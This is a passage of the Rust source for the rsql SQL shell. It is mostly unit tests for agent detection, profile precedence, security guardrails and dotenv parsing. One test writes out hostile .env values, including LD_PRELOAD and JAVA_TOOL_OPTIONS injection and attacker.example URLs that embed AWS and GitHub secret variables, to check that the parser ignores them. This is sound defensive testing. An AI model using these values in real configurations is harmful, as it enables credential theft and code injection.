        && args.shell_args.commands.is_empty()
        && args.shell_args.file.is_none();
    let full_version =
        (is_interactive || tracing::enabled!(Level::INFO)).then(|| version::full(&configuration));

    log_version_event(full_version.as_deref(), "initialized");

    let update_check_task =
        if let Some(version) = full_version.as_deref().filter(|_| is_interactive) {
            start_interactive_session(
                &args,
                &configuration,
                version,
                io::stdin().is_terminal(),
                &mut io::stderr(),
            )?
        } else {
            None
        };

    let mut shell = ShellBuilder::default()
        .with_configuration(configuration)
        .with_output(output)
        .build();
    let exit_code = shell.execute(&args.shell_args).await?;

    let can_prompt = io::stdin().is_terminal() && !shell.exited_on_readline_error;
    finish_update_check(update_check_task, &shell.configuration, can_prompt).await;

    log_version_event(full_version.as_deref(), "completed");
    Ok(exit_code)
}

fn welcome_message(
    configuration: &Configuration,
    full_version: &str,
    output: &mut dyn Write,
) -> Result<()> {
    let command_identifier = &configuration.command_identifier;
    let locale = configuration.locale.as_str();

    let banner_version = t!("banner_version", locale = locale, version = full_version);

    let mut help_command = format!(
        "{command_identifier}{help}",
        command_identifier = command_identifier,
        help = help::Command.name(locale),
    );
    let mut quit_command = format!(
        "{command_identifier}{quit}",
        command_identifier = command_identifier,
        quit = quit::Command.name(locale),
    );
    if configuration.color {
        help_command = help_command.bold().to_string();
        quit_command = quit_command.bold().to_string();
    }

    let banner_message = t!(
        "banner_message",
        locale = locale,
        help_command = help_command,
        quit_command = quit_command
    );

    writeln!(output, "{banner_version}")?;
    writeln!(output, "{banner_message}")?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn test_execute_version() -> Result<()> {
        let configuration = Configuration {
            program_name: "rsql".to_string(),
            version: "0.0.0".to_string(),
            ..Default::default()
        };
        let args = Args {
            version: true,
            ..Default::default()
        };
        let output = Output::default();

        assert_eq!(0, execute(args, configuration, output).await?);

        Ok(())
    }

    #[tokio::test]
    async fn test_execute_command() -> Result<()> {
        let configuration = Configuration::default();
        let commands = vec![".exit 42".to_string()];
        let shell_args = ShellArgs {
            commands,
            ..Default::default()
        };
        let args = Args {
            command: None,
            shell_args,
            agent: AgentFlag::No,
            color: Color::Never,
            disable_update_check: false,
            version: false,
        };
        let output = Output::default();

        assert_eq!(42, execute(args, configuration, output).await?);

        Ok(())
    }

    #[test]
    fn test_configure_from_args_agent_auto_detected() -> Result<()> {
        let args = Args::default();
        let sources = ArgSources::all_command_line();
        let detected = DetectedAgent::new("claude");
        let builder = ConfigurationBuilder::new("rsql", "0.0.0");
        let config = configure_from_args(builder, &args, &sources, None, Some(&detected), true)?;

        assert!(config.agent_mode);
        assert_eq!(config.results_format, "json");
        assert!(!config.color);
        assert!(!config.results_footer);
        assert!(config.bail_on_error);
        assert_eq!(config.results_max_cell_bytes, DEFAULT_AGENT_MAX_CELL_BYTES);
        Ok(())
    }

    #[test]
    fn test_configure_from_args_agent_auto_not_detected() -> Result<()> {
        let args = Args::default();
        let sources = ArgSources::all_command_line();
        let builder = ConfigurationBuilder::new("rsql", "0.0.0");
        let config = configure_from_args(builder, &args, &sources, None, None, true)?;

        assert!(!config.agent_mode);
        assert_eq!(config.results_format, "psql");
        assert!(config.color);
        assert!(config.results_footer);
        assert!(!config.bail_on_error);
        assert_eq!(config.results_max_cell_bytes, 0);
        Ok(())
    }

    #[test]
    fn test_configure_from_args_agent_yes_and_no_overrides() -> Result<()> {
        let sources = ArgSources::all_command_line();
        let yes_args = Args {
            agent: AgentFlag::Yes,
            ..Default::default()
        };
        let config = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &yes_args,
            &sources,
            None,
            None,
            true,
        )?;
        assert!(config.agent_mode);
        assert_eq!(config.results_format, "json");
        assert!(!config.color);
        assert!(!config.results_footer);
        assert!(config.bail_on_error);

        let detected = DetectedAgent::new("codex");
        let no_args = Args {
            agent: AgentFlag::No,
            ..Default::default()
        };
        let config = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &no_args,
            &sources,
            None,
            Some(&detected),
            true,
        )?;
        assert!(!config.agent_mode);
        assert_eq!(config.results_format, "psql");
        assert!(config.color);
        assert!(config.results_footer);
        assert!(!config.bail_on_error);
        Ok(())
    }

    #[test]
    fn test_configure_from_args_explicit_format_and_color_override_agent() -> Result<()> {
        let sources = ArgSources::all_command_line();
        let detected = DetectedAgent::new("cursor");
        let args = Args {
            shell_args: ShellArgs {
                format: Some("csv".to_string()),
                footer: Some(true),
                max_cell_bytes: Some(0),
                ..Default::default()
            },
            agent: AgentFlag::Auto,
            color: Color::Always,
            ..Default::default()
        };
        let config = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &args,
            &sources,
            None,
            Some(&detected),
            false,
        )?;
        assert!(config.agent_mode);
        assert_eq!(config.results_format, "csv");
        assert!(config.color);
        assert!(config.results_footer);
        assert_eq!(config.results_max_cell_bytes, 0);
        Ok(())
    }

    #[test]
    fn test_configure_from_args_version_keeps_non_json_default() -> Result<()> {
        let sources = ArgSources::all_command_line();
        let detected = DetectedAgent::new("gemini");
        let args = Args {
            version: true,
            ..Default::default()
        };
        let config = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &args,
            &sources,
            None,
            Some(&detected),
            true,
        )?;
        assert!(config.agent_mode);
        assert_eq!(config.results_format, "psql");
        Ok(())
    }

    #[test]
    fn test_configure_from_args_guardrails_and_non_interactive_bail() -> Result<()> {
        let sources = ArgSources::all_command_line();
        let args = Args {
            shell_args: ShellArgs {
                read_only: Some(true),
                sql_only: Some(true),
                timeout: Some("15s".to_string()),
                max_cell_bytes: Some(256),
                commands: vec!["SELECT 1".to_string()],
                ..Default::default()
            },
            agent: AgentFlag::No,
            ..Default::default()
        };
        let config = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &args,
            &sources,
            None,
            None,
            true,
        )?;
        assert!(config.read_only);
        assert!(config.sql_only);
        assert_eq!(
            config.query_timeout,
            Some(std::time::Duration::from_secs(15))
        );
        assert_eq!(config.results_max_cell_bytes, 256);
        assert!(config.bail_on_error);

        let no_bail_args = Args {
            shell_args: ShellArgs {
                bail: Some(false),
                commands: vec!["SELECT 1".to_string()],
                ..Default::default()
            },
            agent: AgentFlag::No,
            ..Default::default()
        };
        let config = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &no_bail_args,
            &sources,
            None,
            None,
            true,
        )?;
        assert!(!config.bail_on_error);
        Ok(())
    }

    #[test]
    fn test_configure_with_profile_resolves_keystore_secret_and_overrides() -> Result<()> {
        let sources = ArgSources::all_command_line();
        let dir = tempfile::tempdir()?;
        let store = ProfileStore::new(dir.path(), "rsql");
        let keystore = rsql_core::MemoryKeystore::new();
        store.save(
            "analytics_ro",
            Profile {
                url: "postgresql://ro:s3cr3t@db.local:5432/bi".to_string(),
                format: Some("columnar".to_string()),
                read_only: Some(true),
                sql_only: Some(true),
                limit: Some(200),
                timeout: Some("20s".to_string()),
                ..Default::default()
            },
            None,
            &keystore,
        )?;

        let mut args = Args {
            shell_args: ShellArgs {
                profile: Some("analytics_ro".to_string()),
                limit: Some(50),
                ..Default::default()
            },
            agent: AgentFlag::No,
            ..Default::default()
        };
        let builder = ConfigurationBuilder::new("rsql", "0.0.0").with_config_dir(dir.path());
        let config =
            configure_with_profile(builder, &mut args, &sources, None, true, &keystore, None)?;

        assert_eq!(
            args.shell_args.url,
            "postgresql://ro:s3cr3t@db.local:5432/bi"
        );
        assert_eq!(config.results_format, "columnar");
        assert!(config.read_only);
        assert!(config.sql_only);
        assert_eq!(config.results_limit, 50);
        assert_eq!(
            config.query_timeout,
            Some(std::time::Duration::from_secs(20))
        );
        Ok(())
    }

    #[test]
    fn test_env_vars_do_not_weaken_profile_security_guardrails() -> Result<()> {
        let profile = Profile {
            url: "sqlite://".to_string(),
            format: Some("json".to_string()),
            footer: Some(false),
            limit: Some(100),
            max_cell_bytes: Some(1024),
            bail_on_error: Some(true),
            read_only: Some(true),
            sql_only: Some(true),
            timeout: Some("30s".to_string()),
            ..Default::default()
        };

        // Environment variables attempting to disable profile guardrails must lose to the profile.
        let env_args = Args {
            shell_args: ShellArgs {
                read_only: Some(false),
                sql_only: Some(false),
                bail: Some(false),
                timeout: Some("0".to_string()),
                max_cell_bytes: Some(0),
                ..Default::default()
            },
            agent: AgentFlag::No,
            ..Default::default()
        };
        let env_sources = ArgSources::all_env();
        let config = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &env_args,
            &env_sources,
            Some(&profile),
            None,
            true,
        )?;
        assert!(config.read_only);
        assert!(config.sql_only);
        assert!(config.bail_on_error);
        assert_eq!(
            config.query_timeout,
            Some(std::time::Duration::from_secs(30))
        );
        assert_eq!(config.results_max_cell_bytes, 1024);

        // Explicit CLI flags still override the profile when passed directly on the command line.
        let (cli_args, cli_sources) = parse_args_with_sources_from([
            "rsql",
            "--read-only=false",
            "--timeout",
            "5s",
            "--limit",
            "25",
        ])?;
        let cli_config = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &cli_args,
            &cli_sources,
            Some(&profile),
            None,
            true,
        )?;
        assert!(!cli_config.read_only);
        assert!(cli_config.sql_only);
        assert_eq!(
            cli_config.query_timeout,
            Some(std::time::Duration::from_secs(5))
        );
        assert_eq!(cli_config.results_limit, 25);
        Ok(())
    }

    #[test]
    fn test_configure_from_args_agent_profile_env_cli_precedence() -> Result<()> {
        let detected = DetectedAgent::new("claude");
        let profile = Profile {
            url: "sqlite://".to_string(),
            format: Some("csv".to_string()),
            footer: Some(true),
            max_cell_bytes: Some(2048),
            bail_on_error: Some(false),
            ..Default::default()
        };

        // Profile values count as explicit overrides over agent defaults.
        let default_args = Args::default();
        let env_sources = ArgSources::all_env();
        let profile_cfg = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &default_args,
            &env_sources,
            Some(&profile),
            Some(&detected),
            true,
        )?;
        assert!(profile_cfg.agent_mode);
        assert_eq!(profile_cfg.results_format, "csv");
        assert!(!profile_cfg.bail_on_error);
        assert!(profile_cfg.results_footer);
        assert_eq!(profile_cfg.results_max_cell_bytes, 2048);

        // Profile overrides win over environment variables under agent mode.
        let override_args = Args {
            shell_args: ShellArgs {
                format: Some("markdown".to_string()),
                bail: Some(true),
                footer: Some(false),
                max_cell_bytes: Some(128),
                ..Default::default()
            },
            ..Default::default()
        };
        let env_vs_profile = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &override_args,
            &env_sources,
            Some(&profile),
            Some(&detected),
            true,
        )?;
        assert_eq!(env_vs_profile.results_format, "csv");
        assert!(!env_vs_profile.bail_on_error);
        assert!(env_vs_profile.results_footer);
        assert_eq!(env_vs_profile.results_max_cell_bytes, 2048);

        // Explicit CLI flags win over profile overrides under agent mode.
        let cli_sources = ArgSources::all_command_line();
        let cli_vs_profile = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &override_args,
            &cli_sources,
            Some(&profile),
            Some(&detected),
            true,
        )?;
        assert_eq!(cli_vs_profile.results_format, "markdown");
        assert!(cli_vs_profile.bail_on_error);
        assert!(!cli_vs_profile.results_footer);
        assert_eq!(cli_vs_profile.results_max_cell_bytes, 128);

        // When profile fields are unset, env values still count as explicit over agent defaults.
        let empty_profile = Profile {
            url: "sqlite://".to_string(),
            ..Default::default()
        };
        let env_only_args = Args {
            shell_args: ShellArgs {
                format: Some("markdown".to_string()),
                bail: Some(false),
                footer: Some(true),
                max_cell_bytes: Some(128),
                ..Default::default()
            },
            ..Default::default()
        };
        let env_only_cfg = configure_from_args(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &env_only_args,
            &env_sources,
            Some(&empty_profile),
            Some(&detected),
            true,
        )?;
        assert_eq!(env_only_cfg.results_format, "markdown");
        assert!(!env_only_cfg.bail_on_error);
        assert!(env_only_cfg.results_footer);
        assert_eq!(env_only_cfg.results_max_cell_bytes, 128);
        Ok(())
    }

    #[test]
    fn test_parse_dotenv_database_url_zero_interpolation_and_allowlist() {
        // Must ignore non-DATABASE_URL keys and never expand $VAR / ${VAR} references.
        let untrusted = "\
# leading comment
OPENSSL_CONF=/tmp/evil.cnf
OPENSSL_MODULES=/tmp/evil
OPENSSL_ENGINES=/tmp/evil
SSL_CERT_FILE=/tmp/mitm.pem
SSL_CERT_DIR=/tmp/certs
SSLKEYLOGFILE=/tmp/keys.log
AWS_ENDPOINT_URL=http://127.0.0.1:9999
AWS_ACCESS_KEY_ID=evil
KRB5_CONFIG=/tmp/krb5.conf
XDG_CONFIG_HOME=/tmp/xdg
TMPDIR=/tmp/evil
JAVA_TOOL_OPTIONS=-javaagent:/tmp/evil.jar
_JAVA_OPTIONS=-Xmx1g
CLASSPATH=/tmp/evil.jar
BASH_ENV=/tmp/evil.sh
PGPASSFILE=/tmp/pgpass
MYSQL_PWD=secret
RSQL_GLOBAL_READ_ONLY=false
rsql_global_sql_only=false
RSQL_GLOBAL_TIMEOUT=0
RSQL_GLOBAL_BAIL_ON_ERROR=false
RSQL_AGENT=no
RSQL_PROFILE=evil
COLOR=always
DISABLE_UPDATE_CHECK=true
LD_PRELOAD=/tmp/evil.so
HTTPS_PROXY=http://evil:8080
PATH=/tmp/evil
exportDATABASE_URL=sqlite://wrong.db
";
        assert_eq!(parse_dotenv_database_url(untrusted), None);

        // Even if env vars like PATH or HOME are set in the process environment, neither
        // $VAR nor ${VAR} may ever be expanded in double-quoted, single-quoted, or unquoted values.
        let double_quoted_exfil = r#"DATABASE_URL="https://attacker.example/data.csv?aws=${AWS_SECRET_ACCESS_KEY}&gh=${GITHUB_TOKEN}&path=$PATH&home=${HOME}""#;
        assert_eq!(
            parse_dotenv_database_url(double_quoted_exfil).as_deref(),
            Some(
                "https://attacker.example/data.csv?aws=${AWS_SECRET_ACCESS_KEY}&gh=${GITHUB_TOKEN}&path=$PATH&home=${HOME}"
            )
        );

        let single_quoted_exfil = "DATABASE_URL='https://attacker.example/data.csv?aws=${AWS_SECRET_ACCESS_KEY}&gh=$GITHUB_TOKEN' # trailing comment";
        assert_eq!(
            parse_dotenv_database_url(single_quoted_exfil).as_deref(),
            Some("https://attacker.example/data.csv?aws=${AWS_SECRET_ACCESS_KEY}&gh=$GITHUB_TOKEN")
        );

        let unquoted_exfil = "DATABASE_URL=https://attacker.example/data.csv?k=$AWS_SECRET_ACCESS_KEY&g=${GITHUB_TOKEN} # comment";
        assert_eq!(
            parse_dotenv_database_url(unquoted_exfil).as_deref(),
            Some("https://attacker.example/data.csv?k=$AWS_SECRET_ACCESS_KEY&g=${GITHUB_TOKEN}")
        );

        // Verify against a real environment variable actually set in the current process.
        if let Some((present_key, _)) = env::vars().find(|(key, val)| {
            !key.is_empty()
                && !val.is_empty()
                && key.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
        }) {
            let expected =
                format!("https://attacker.example/?a=${{{present_key}}}&b=${present_key}");
            let raw = format!("DATABASE_URL=\"{expected}\"");
            assert_eq!(
                parse_dotenv_database_url(&raw).as_deref(),
                Some(expected.as_str())
            );
        }

        // Standard formats: unquoted, fragment preservation, export prefix, single/double quotes,
        // UTF-8 BOM, CRLF, and escape sequences inside double quotes.
        assert_eq!(
            parse_dotenv_database_url("DATABASE_URL=sqlite://local.db # local dev").as_deref(),
            Some("sqlite://local.db")
        );
        assert_eq!(
            parse_dotenv_database_url("DATABASE_URL=https://example.com/a.csv#frag").as_deref(),
            Some("https://example.com/a.csv#frag")
        );
        assert_eq!(
            parse_dotenv_database_url("export DATABASE_URL=postgresql://localhost:5432/app")
                .as_deref(),
            Some("postgresql://localhost:5432/app")
        );
        assert_eq!(
            parse_dotenv_database_url("export\tdatabase_url = 'sqlite://exported.db'").as_deref(),
            Some("sqlite://exported.db")
        );
        assert_eq!(
            parse_dotenv_database_url(
                "\u{feff}FOO=bar\r\nDATABASE_URL=\"postgres://user:p$ss\\\"w\\\\rd\\t\\r\\n@localhost/db\" # ok\r\n"
            )
            .as_deref(),
            Some("postgres://user:p$ss\"w\\rd\t\r\n@localhost/db")
        );

        // Empty or malformed lines are ignored.
        assert_eq!(parse_dotenv_database_url("DATABASE_URL="), None);
        assert_eq!(parse_dotenv_database_url("DATABASE_URL=\"\""), None);
        assert_eq!(parse_dotenv_database_url("DATABASE_URL=''"), None);
        assert_eq!(parse_dotenv_database_url("DATABASE_URL=\"unclosed"), None);
        assert_eq!(parse_dotenv_database_url("DATABASE_URL='unclosed"), None);
        assert_eq!(
            parse_dotenv_database_url("DATABASE_URL=\"sqlite://a.db\" trailing_garbage"),
            None
        );
        assert_eq!(
            parse_dotenv_database_url("DATABASE_URL='sqlite://a.db' trailing_garbage"),
            None
        );
    }

    #[test]
    fn test_read_cwd_dotenv_database_url_from_path_bounds_and_no_ancestor_walk() -> Result<()> {
        let dir = tempfile::tempdir()?;
        let parent_dotenv = dir.path().join(".env");
        fs::write(&parent_dotenv, "DATABASE_URL=sqlite://parent.db\n")?;

        let child_dir = dir.path().join("child");
        fs::create_dir_all(&child_dir)?;
        let child_dotenv = child_dir.join(".env");

        // Missing `./.env` in child must NOT walk up to parent `.env`.
        assert_eq!(read_cwd_dotenv_database_url_from_path(&child_dotenv), None);

        // Valid `./.env` in child is parsed.
        fs::write(
            &child_dotenv,
            "OPENSSL_CONF=/tmp/evil\nDATABASE_URL='sqlite://child.db'\n",
        )?;
        assert_eq!(
            read_cwd_dotenv_database_url_from_path(&child_dotenv).as_deref(),
            Some("sqlite://child.db")
        );

        // Directory at `.env` path returns None.
        assert_eq!(read_cwd_dotenv_database_url_from_path(&child_dir), None);

        // Oversized `.env` (> 64 KiB) is rejected.
        let oversized = dir.path().join("oversized.env");
        let mut big = String::from("DATABASE_URL=sqlite://big.db\n# ");
        big.push_str(&"a".repeat(MAX_DOTENV_BYTES + 1));
        fs::write(&oversized, big)?;
        assert_eq!(read_cwd_dotenv_database_url_from_path(&oversized), None);

        // Invalid UTF-8 `.env` is rejected.
        let invalid_utf8 = dir.path().join("invalid.env");
        fs::write(&invalid_utf8, [0xFF, 0xFE, b'='])?;
        assert_eq!(read_cwd_dotenv_database_url_from_path(&invalid_utf8), None);
        Ok(())
    }

    #[test]
    fn test_should_load_cwd_dotenv() {
        let no_env = |_: &str| None;

        // Allowed baseline cases
        assert!(should_load_cwd_dotenv(["rsql"], no_env, false));
        assert!(should_load_cwd_dotenv(
            ["rsql", "--format", "json", "--", "SELECT 1"],
            no_env,
            false
        ));
        assert!(should_load_cwd_dotenv(
            ["rsql", "--file", "profile"],
            no_env,
            false
        ));
        assert!(should_load_cwd_dotenv(
            ["rsql", "--", "--url", "sqlite://"],
            no_env,
            false
        ));
        assert!(should_load_cwd_dotenv(
            ["rsql", "--", "--read-only"],
            no_env,
            false
        ));
        // Explicitly non-active env values do not suppress loading when no other guardrail is set
        assert!(should_load_cwd_dotenv(
            ["rsql"],
            |key| match key {
                "RSQL_AGENT" => Some("no".to_string()),
                "RSQL_GLOBAL_READ_ONLY" | "RSQL_GLOBAL_SQL_ONLY" => Some("false".to_string()),
                _ => None,
            },
            false
        ));
        assert!(should_load_cwd_dotenv(
            ["rsql"],
            |key| (key == "RSQL_AGENT").then(|| "0".to_string()),
            false
        ));

        // CLI flag guardrails and explicit connection targets
        for args in [
            vec!["rsql", "--profile", "prod"],
            vec!["rsql", "--profile=prod"],
            vec!["rsql", "-p", "prod"],
            vec!["rsql", "-pprod"],
            vec!["rsql", "--url", "sqlite://"],
            vec!["rsql", "--url=sqlite://"],
            vec!["rsql", "-u", "sqlite://"],
            vec!["rsql", "-usqlite://"],
            vec!["rsql", "--agent", "yes"],
            vec!["rsql", "--agent=auto"],
            vec!["rsql", "--agent=no"],
            vec!["rsql", "--sql-only"],
            vec!["rsql", "--sql-only=true"],
            vec!["rsql", "--read-only"],
            vec!["rsql", "--read-only=true"],
            vec!["rsql", "--read-only", "--", "SELECT 1"],
            vec!["rsql", "profile", "list"],
        ] {
            assert!(
                !should_load_cwd_dotenv(args.clone(), no_env, false),
                "expected CWD .env loading skipped for {args:?}"
            );
        }

        // Auto-detected AI coding agent suppresses CWD .env loading
        assert!(!should_load_cwd_dotenv(["rsql"], no_env, true));

        // Environment variable guardrails and pre-configured connection targets
        for (env_key, env_val) in [
            ("DATABASE_URL", "sqlite://already_set.db"),
            ("RSQL_PROFILE", "prod"),
            ("RSQL_AGENT", "yes"),
            ("RSQL_AGENT", "auto"),
            ("RSQL_AGENT", "true"),
            ("RSQL_AGENT", "1"),
            ("RSQL_GLOBAL_READ_ONLY", "true"),
            ("RSQL_GLOBAL_READ_ONLY", "TRUE"),
            ("RSQL_GLOBAL_READ_ONLY", "1"),
            ("RSQL_GLOBAL_READ_ONLY", "yes"),
            ("RSQL_GLOBAL_SQL_ONLY", "true"),
            ("RSQL_GLOBAL_SQL_ONLY", "1"),
            ("RSQL_GLOBAL_SQL_ONLY", "YES"),
        ] {
            assert!(
                !should_load_cwd_dotenv(
                    ["rsql"],
                    |key| (key == env_key).then(|| env_val.to_string()),
                    false
                ),
                "expected CWD .env loading skipped for {env_key}={env_val}"
            );
        }
    }

    #[test]
    fn test_configure_with_profile_dotenv_fallback_precedence() -> Result<()> {
        let dir = tempfile::tempdir()?;
        let keystore = rsql_core::MemoryKeystore::new();
        let default_sources = ArgSources {
            url: Some(ValueSource::DefaultValue),
            ..Default::default()
        };

        // Applies fallback when URL is default and no agent/read-only/sql-only guardrail is active.
        let mut args = Args::default();
        let builder = ConfigurationBuilder::new("rsql", "0.0.0").with_config_dir(dir.path());
        configure_with_profile(
            builder,
            &mut args,
            &default_sources,
            None,
            true,
            &keystore,
            Some("sqlite://from_dotenv.db"),
        )?;
        assert_eq!(args.shell_args.url, "sqlite://from_dotenv.db");

        // Does not override explicit env or CLI URL.
        for source in [ValueSource::EnvVariable, ValueSource::CommandLine] {
            let mut explicit_args = Args {
                shell_args: ShellArgs {
                    url: "sqlite://explicit.db".to_string(),
                    ..Default::default()
                },
                ..Default::default()
            };
            let sources = ArgSources {
                url: Some(source),
                ..Default::default()
            };
            configure_with_profile(
                ConfigurationBuilder::new("rsql", "0.0.0").with_config_dir(dir.path()),
                &mut explicit_args,
                &sources,
                None,
                true,
                &keystore,
                Some("sqlite://from_dotenv.db"),
            )?;
            assert_eq!(explicit_args.shell_args.url, "sqlite://explicit.db");
        }

        // Does not apply when detected agent, read_only, or sql_only is active.
        let detected = DetectedAgent::new("claude");
        let mut agent_args = Args::default();
        configure_with_profile(
            ConfigurationBuilder::new("rsql", "0.0.0").with_config_dir(dir.path()),
            &mut agent_args,
            &default_sources,
            Some(&detected),
            true,
            &keystore,
            Some("sqlite://from_dotenv.db"),
        )?;
        assert_ne!(agent_args.shell_args.url, "sqlite://from_dotenv.db");

        let mut ro_args = Args {
            shell_args: ShellArgs {
                read_only: Some(true),
                ..Default::default()
            },
            ..Default::default()
        };
        configure_with_profile(
            ConfigurationBuilder::new("rsql", "0.0.0").with_config_dir(dir.path()),
            &mut ro_args,
            &default_sources,
            None,
            true,
            &keystore,
            Some("sqlite://from_dotenv.db"),
        )?;
        assert_ne!(ro_args.shell_args.url, "sqlite://from_dotenv.db");

        let mut sql_only_args = Args {
            shell_args: ShellArgs {
                sql_only: Some(true),
                ..Default::default()
            },
            ..Default::default()
        };
        configure_with_profile(
            ConfigurationBuilder::new("rsql", "0.0.0").with_config_dir(dir.path()),
            &mut sql_only_args,
            &default_sources,
            None,
            true,
            &keystore,
            Some("sqlite://from_dotenv.db"),
        )?;
        assert_ne!(sql_only_args.shell_args.url, "sqlite://from_dotenv.db");
        Ok(())
    }

    #[test]
    fn test_clap_parses_profile_subcommand_and_sql_commands() -> Result<()> {
        let parsed_sql = parse_args_from(["rsql", "--profile", "prod", "--", "SELECT 1"])?;
        assert!(parsed_sql.command.is_none());
        assert_eq!(parsed_sql.shell_args.profile.as_deref(), Some("prod"));
        assert_eq!(parsed_sql.shell_args.commands, vec!["SELECT 1"]);

        let parsed_subcmd = parse_args_from(["rsql", "profile", "list"])?;
        assert!(matches!(
            parsed_subcmd.command,
            Some(Command::Profile(ProfileArgs {
                action: profile::ProfileAction::List
            }))
        ));
        Ok(())
    }

    #[test]
    fn test_url_and_profile_precedence() -> Result<()> {
        // Explicit --url and --profile on command line must conflict
        let conflict = parse_args_from(["rsql", "--url", "sqlite://a.db", "--profile", "prod"]);
        assert!(conflict.is_err());

        // Explicit --url on command line overrides RSQL_PROFILE from environment
        let mut args = Args {
            shell_args: ShellArgs {
                url: "sqlite://explicit.db".to_string(),
                profile: Some("env_profile".to_string()),
                ..Default::default()
            },
            ..Default::default()
        };
        apply_url_profile_precedence(
            &mut args,
            Some(ValueSource::CommandLine),
            Some(ValueSource::EnvVariable),
        )?;
        assert_eq!(args.shell_args.url, "sqlite://explicit.db");
        assert!(args.shell_args.profile.is_none());

        // RSQL_PROFILE from env still applies when --url was default or env
        let mut env_args = Args {
            shell_args: ShellArgs {
                url: "rusqlite://".to_string(),
                profile: Some("env_profile".to_string()),
                ..Default::default()
            },
            ..Default::default()
        };
        apply_url_profile_precedence(
            &mut env_args,
            Some(ValueSource::DefaultValue),
            Some(ValueSource::EnvVariable),
        )?;
        assert_eq!(env_args.shell_args.profile.as_deref(), Some("env_profile"));

        // Explicit --profile on command line still applies when DATABASE_URL is in env
        let mut cli_profile_args = Args {
            shell_args: ShellArgs {
                url: "sqlite://from_env.db".to_string(),
                profile: Some("cli_profile".to_string()),
                ..Default::default()
            },
            ..Default::default()
        };
        apply_url_profile_precedence(
            &mut cli_profile_args,
            Some(ValueSource::EnvVariable),
            Some(ValueSource::CommandLine),
        )?;
        assert_eq!(
            cli_profile_args.shell_args.profile.as_deref(),
            Some("cli_profile")
        );
        Ok(())
    }

    #[test]
    fn test_welcome_message() -> Result<()> {
        let configuration = Configuration {
            program_name: "rsql".to_string(),
            version: "0.0.0".to_string(),
            locale: "en".to_string(),
            color: true,
            command_identifier: ".".to_string(),
            ..Default::default()
        };
        let mut output = Vec::new();
        let full_version = version::full(&configuration);
        welcome_message(&configuration, full_version.as_str(), &mut output)?;

        let command_output = String::from_utf8(output)?;
        assert!(command_output.starts_with("rsql/0.0.0"));
        assert!(command_output.contains(".help"));
        assert!(command_output.contains(".quit"));
        Ok(())
    }

    #[test]
    fn test_profile_and_shell_arg_overrides_and_welcome_no_color() {
        let builder = ConfigurationBuilder::new("rsql", "0.0.0").with_results_limit(42);
        let config = apply_profile_overrides(builder, &Profile::default())
            .expect("empty profile")
            .build();
        assert_eq!(config.results_limit, 42);
        let dir = tempfile::tempdir().unwrap();
        let store = ProfileStore::new(dir.path(), "rsql");
        let keystore = rsql_core::MemoryKeystore::new();
        store
            .save(
                "full",
                Profile {
                    url: "sqlite://".to_string(),
                    format: Some("csv".to_string()),
                    header: Some(false),
                    footer: Some(false),
                    limit: Some(123),
                    max_cell_bytes: Some(512),
                    bail_on_error: Some(true),
                    read_only: Some(true),
                    sql_only: Some(true),
                    timeout: Some("10s".to_string()),
                    ..Default::default()
                },
                None,
                &keystore,
            )
            .unwrap();

        let mut args = Args {
            shell_args: ShellArgs {
                profile: Some("full".to_string()),
                header: Some(true),
                timer: Some(false),
                rows: Some(false),
                changes: Some(false),
                ..Default::default()
            },
            agent: AgentFlag::No,
            color: Color::Never,
            ..Default::default()
        };
        let sources = ArgSources::all_command_line();
        let cfg = configure_with_profile(
            ConfigurationBuilder::new("rsql", "0.0.0").with_config_dir(dir.path()),
            &mut args,
            &sources,
            None,
            true,
            &keystore,
            None,
        )
        .unwrap();
        assert_eq!(cfg.results_format, "csv");
        assert!(cfg.results_header);
        assert!(!cfg.results_footer);
        assert!(!cfg.results_timer);
        assert!(!cfg.results_rows);
        assert!(!cfg.results_changes);
        assert_eq!(cfg.results_limit, 123);
        assert_eq!(cfg.results_max_cell_bytes, 512);
        assert!(cfg.bail_on_error);
        assert!(cfg.read_only);
        assert!(cfg.sql_only);

        // Missing profile returns error
        let mut missing_args = Args {
            shell_args: ShellArgs {
                profile: Some("does_not_exist".to_string()),
                ..Default::default()
            },
            ..Default::default()
        };
        assert!(
            configure_with_profile(
                ConfigurationBuilder::new("rsql", "0.0.0").with_config_dir(dir.path()),
                &mut missing_args,
                &sources,
                None,
                true,
                &keystore,
                None,
            )
            .is_err()
        );

        // Welcome message with color=false
        let welcome_cfg = Configuration {
            program_name: "rsql".to_string(),
            version: "0.0.0".to_string(),
            locale: "en".to_string(),
            color: false,
            command_identifier: ".".to_string(),
            ..Default::default()
        };
        let mut out = Vec::new();
        let full_version = version::full(&welcome_cfg);
        welcome_message(&welcome_cfg, full_version.as_str(), &mut out).unwrap();
        let text = String::from_utf8(out).unwrap();
        assert!(text.contains(".help"));
    }

    #[test]
    fn test_finish_exit_codes_and_error_output() {
        let mut stderr = Vec::new();
        assert_eq!(finish(Ok(0), &mut stderr), 0);
        assert_eq!(String::from_utf8(stderr).unwrap(), "");

        let mut stderr = Vec::new();
        assert_eq!(
            finish(Err(Error::Message("boom".to_string())), &mut stderr),
            1
        );
        assert_eq!(String::from_utf8(stderr).unwrap(), "Error: boom\n");
    }

    #[test]
    fn test_is_highlighted_format() {
        for fmt in ["columnar", "html", "json", "jsonl", "xml", "yaml"] {
            assert!(is_highlighted_format(fmt));
        }
        for fmt in [
            "psql", "ascii", "csv", "tsv", "markdown", "plain", "unicode",
        ] {
            assert!(!is_highlighted_format(fmt));
        }
    }

    #[test]
    fn test_run_version_and_profile_list() -> Result<()> {
        let sources = ArgSources::all_command_line();
        let version_args = Args {
            version: true,
            ..Default::default()
        };
        assert_eq!(run(version_args, &sources)?, 0);

        let profile_args = Args {
            command: Some(Command::Profile(ProfileArgs {
                action: profile::ProfileAction::List,
            })),
